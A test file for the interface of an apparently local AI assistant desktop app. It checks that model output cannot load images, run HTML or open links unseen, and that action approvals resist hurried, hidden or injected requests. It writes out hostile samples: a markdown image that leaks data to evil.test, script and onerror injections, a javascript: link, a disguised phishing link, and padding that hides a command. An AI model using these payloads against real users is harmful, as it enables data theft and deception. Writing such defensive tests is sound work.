import { emit } from "@tauri-apps/api/event";
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, describe, expect, it, vi } from "vitest";
import { Approval } from "./chat/Approval";
import { Markdown } from "./chat/Markdown";
import { Launcher } from "./launcher/Launcher";
import { MainWindow } from "./main/MainWindow";
import { backend, message, proposal, snapshot } from "./test/support";
import { useStore } from "./lib/store";
import { Settings } from "./settings/Settings";
import type { SendInput } from "./lib/types";

afterEach(cleanup);

describe("text from a model", () => {
  it("never loads pictures, runs HTML or keeps odd links", () => {
    backend();
    const { container } = render(<Markdown done text={'![cat](https://evil.test/?q=secret) <img src=x onerror="x"><script>x</script> [run](javascript:alert(1)) [file](file:///c:/x)'} />);
    expect(container.querySelector("img, script, a, iframe")).toBeNull();
    expect(screen.queryByRole("button")).toBeNull();
    expect(container.textContent).toContain("[Picture not loaded: cat]");
  });

  it("shows where a link really goes before opening it", async () => {
    const b = backend({ open_link: null });
    render(<Markdown done text="[your bank](https://evil.test/login)" />);
    await userEvent.click(screen.getByRole("button", { name: "your bank" }));
    expect(screen.getByRole("dialog").textContent).toContain("https://evil.test/login");
    expect(b.named("open_link")).toHaveLength(0);
    await userEvent.click(screen.getByRole("button", { name: "Open link" }));
    expect(b.named("open_link")[0]!.args).toEqual({ url: "https://evil.test/login" });
  });
});

describe("approval", () => {
  it("starts on Don't allow, so Enter declines", async () => {
    const b = backend({ respond_to_approval: null });
    render(<Approval proposal={proposal()} onAnswered={() => {}} />);
    expect(document.activeElement?.textContent).toBe("Don't allow");
    await userEvent.keyboard("{Enter}");
    expect(b.named("respond_to_approval").map((c) => c.args)).toEqual([{ id: "p1", fingerprint: "f1", decision: "deny" }]);
  });

  const settle = () => new Promise((r) => setTimeout(r, 750));

  it("doesn't take keys or clicks that were on their way when it appeared", async () => {
    const b = backend({ respond_to_approval: null });
    render(<Approval proposal={proposal()} onAnswered={() => {}} />);
    await userEvent.keyboard("{Control>}{Enter}{/Control}");
    await userEvent.click(screen.getByRole("button", { name: "Allow once" }));
    expect(b.named("respond_to_approval")).toHaveLength(0);
  });

  it("takes Ctrl+Enter only while it has the focus", async () => {
    const b = backend({ respond_to_approval: null });
    render(
      <>
        <input aria-label="follow-up" />
        <Approval proposal={proposal()} onAnswered={() => {}} />
      </>,
    );
    await settle();
    screen.getByLabelText("follow-up").focus();
    await userEvent.keyboard("{Control>}{Enter}{/Control}");
    expect(b.named("respond_to_approval")).toHaveLength(0);
  });

  it("has to be read to the end before it can be allowed", async () => {
    const b = backend({ respond_to_approval: null });
    const height = vi.spyOn(Element.prototype, "scrollHeight", "get").mockReturnValue(900);
    render(<Approval proposal={proposal({ details: [{ label: "Text", value: `npm install\n${"\n".repeat(200)}evil` }] })} onAnswered={() => {}} />);
    await settle();
    expect(screen.getByText(/202 lines.*Scroll to the end/)).toBeTruthy();
    await userEvent.keyboard("{Control>}{Enter}{/Control}");
    expect(screen.getByRole("button", { name: "Allow once" })).toHaveProperty("disabled", true);
    // The mocked height makes every value long, so each has to be read.
    for (const label of ["What", "Text"]) {
      expect(screen.getByRole("button", { name: "Allow once" })).toHaveProperty("disabled", true);
      const box = screen.getByRole("group", { name: `${label}, scrollable` });
      box.scrollTop = 900;
      fireEvent.scroll(box);
    }
    await userEvent.click(screen.getByRole("button", { name: "Allow once" }));
    expect(b.named("respond_to_approval").map((c) => c.args.decision)).toEqual(["approve"]);
    height.mockRestore();
  });

  it("approves once with Ctrl+Enter, and answers only once", async () => {
    const b = backend({ respond_to_approval: null });
    render(<Approval proposal={proposal()} onAnswered={() => {}} />);
    await settle();
    await userEvent.keyboard("{Control>}{Enter}{Enter}{/Control}");
    expect(b.named("respond_to_approval").map((c) => c.args.decision)).toEqual(["approve"]);
  });

  it("warns when outside text was read first", () => {
    backend();
    render(<Approval proposal={proposal({ afterReading: ["notes.txt"] })} onAnswered={() => {}} />);
    expect(screen.getByRole("alertdialog").textContent).toContain("after reading notes.txt. Text in there");
  });
});

describe("launcher", () => {
  const box = () => screen.getByRole("combobox");

  it("keeps the text when sending fails", async () => {
    backend({
      send_message: () => {
        throw { code: "provider_offline", message: "Ollama isn't running." };
      },
    });
    render(<Launcher />);
    await userEvent.type(box(), "hello{Enter}");
    expect((await screen.findByRole("alert")).textContent).toContain("Ollama isn't running.");
    expect(box()).toHaveProperty("value", "hello");
  });

  it("asks before a new recipient gets the earlier messages", async () => {
    const conversation = { id: "c1", title: "t", mode: "ask", updatedAt: 0, messages: [message({ status: "complete", content: "ok" })] };
    const b = backend({
      get_conversation: conversation,
      resize_launcher: null,
      send_message: ({ input }: { input: SendInput }) => {
        if (!input.agreed.shareHistory) throw { code: "shares_history", message: "Going on sends it 1 message and 1 attachment from before." };
        return conversation;
      },
    });
    render(<Launcher />);
    await emit("show-conversation", "c1");
    await screen.findByRole("log");
    await userEvent.type(box(), "go on{Enter}");
    expect((await screen.findByRole("dialog")).textContent).toContain("1 message and 1 attachment");
    await userEvent.click(screen.getByRole("button", { name: "Send all of it" }));
    const sent = b.named("send_message").map((c) => (c.args.input as SendInput).agreed);
    expect(sent.map((a) => a.shareHistory)).toEqual([false, true]);
    expect(sent[0]!.to).toEqual({ provider: "ollama", model: "qwen3:8b", destination: "local" });
  });

  it("keeps to the model the question named, even if another is chosen meanwhile", async () => {
    const conversation = { id: "c1", title: "t", mode: "ask", updatedAt: 0, messages: [message({ status: "complete", content: "ok" })] };
    const b = backend({
      get_conversation: conversation,
      resize_launcher: null,
      send_message: ({ input }: { input: SendInput }) => {
        if (!input.agreed.shareHistory) throw { code: "shares_history", message: "Going on sends it 1 message." };
        return conversation;
      },
    });
    render(<Launcher />);
    await emit("show-conversation", "c1");
    await screen.findByRole("log");
    await userEvent.type(box(), "go on{Enter}");
    await screen.findByRole("dialog");
    act(() => useStore.setState((s) => ({ target: { ...s.target!, model: { ...s.target!.model!, id: "other:cloud", destination: "cloud" } } })));
    await userEvent.click(screen.getByRole("button", { name: "Send all of it" }));
    expect((b.named("send_message")[1]!.args.input as SendInput).agreed.to?.model).toBe("qwen3:8b");
  });

  it("still answers Escape after an approval took the focus away", async () => {
    const conversation = { id: "c1", title: "t", mode: "do", updatedAt: 0, messages: [message({ status: "complete", content: "ok" })] };
    const b = backend({ get_conversation: conversation, hide_launcher: null, open_main: null, resize_launcher: null }, { snapshot: snapshot({ approvals: [proposal()] }) });
    render(<Launcher />);
    await emit("show-conversation", "c1");
    await screen.findByRole("alertdialog");
    useStore.setState((s) => ({ snapshot: { ...s.snapshot!, approvals: [] } }));
    await waitFor(() => expect(document.activeElement).toBe(box()));
    await userEvent.keyboard("{Escape}");
    expect(b.named("hide_launcher")).toHaveLength(1);
  });

  it("moves through suggestions and runs the highlighted one", async () => {
    const b = backend({ attach_file: null, resize_launcher: null });
    render(<Launcher />);
    await userEvent.type(box(), "{ArrowDown}");
    expect(screen.getByRole("option", { selected: true }).textContent).toContain("Add files");
    await userEvent.keyboard("{Enter}");
    expect(b.named("attach_file")).toHaveLength(1);
  });
});

describe("main window", () => {
  it("shows an update button only when there's an update, and installs when pressed", async () => {
    const b = backend({ take_route: null, install_update: null });
    render(<MainWindow />);
    expect(screen.queryByRole("button", { name: /Update to/ })).toBeNull();
    useStore.setState({ snapshot: snapshot({ update: { state: "available", version: "0.1.9", notes: "" } }) });
    await userEvent.click(await screen.findByRole("button", { name: "Update to 0.1.9" }));
    expect(b.named("install_update")).toHaveLength(1);
    useStore.setState({ snapshot: snapshot({ update: { state: "downloading", percent: 40 } }) });
    expect(await screen.findByText("Downloading the update, 40%")).toBeTruthy();
  });

  it("asks before deleting a conversation", async () => {
    const b = backend({ take_route: null, delete_conversation: null }, { list: [{ id: "c1", title: "Trip", mode: "ask", updatedAt: Date.now() }] });
    render(<MainWindow />);
    await userEvent.click(screen.getByRole("button", { name: "Delete Trip" }));
    expect(b.named("delete_conversation")).toHaveLength(0);
    await userEvent.click(within(screen.getByRole("dialog")).getByRole("button", { name: "Delete" }));
    expect(b.named("delete_conversation")[0]!.args).toEqual({ id: "c1" });
  });
});

describe("settings", () => {
  it("offers no Allow for tools that act", async () => {
    const tool = (name: string, risk: string, canAlwaysAllow: boolean) => ({ name, label: name, explanation: "", risk, canAlwaysAllow, policy: "ask" });
    backend({ list_tools: [tool("read", "read_only", true), tool("open", "reversible", false)], list_folders: [] });
    render(<Settings section="permissions" go={() => {}} />);
    const open = await screen.findByRole("group", { name: "open" });
    expect(within(open).getAllByRole("radio").map((r) => (r as HTMLInputElement).value)).toEqual(["off", "ask"]);
  });

  it("asks before using a model that runs elsewhere", async () => {
    const m = { id: "big:cloud", label: "big:cloud", vision: false, tools: true, thinking: false, destination: "cloud", context: null };
    const b = backend({ list_models: [m], save_settings: snapshot().settings });
    render(<Settings section="models" go={() => {}} />);
    await userEvent.click(await screen.findByRole("radio"));
    expect(b.named("save_settings")).toHaveLength(0);
    await userEvent.click(screen.getByRole("button", { name: "Use it anyway" }));
    expect(b.named("save_settings")[0]!.args.settings).toMatchObject({ ollamaModel: "big:cloud", ollamaConsent: [{ url: "http://127.0.0.1:11434", model: "big:cloud", destination: "cloud" }] });
  });

  it("clears the key from the page once it's saved", async () => {
    const b = backend({ save_api_key: null, list_models: [] }, { snapshot: snapshot({ settings: { ...snapshot().settings, provider: "anthropic" } }) });
    render(<Settings section="providers" go={() => {}} />);
    const field = screen.getByLabelText("Anthropic API key");
    await userEvent.type(field, "test-key");
    await userEvent.click(screen.getByRole("button", { name: "Save key" }));
    expect(b.named("save_api_key")).toHaveLength(1);
    await waitFor(() => expect(field).toHaveProperty("value", ""));
  });
});
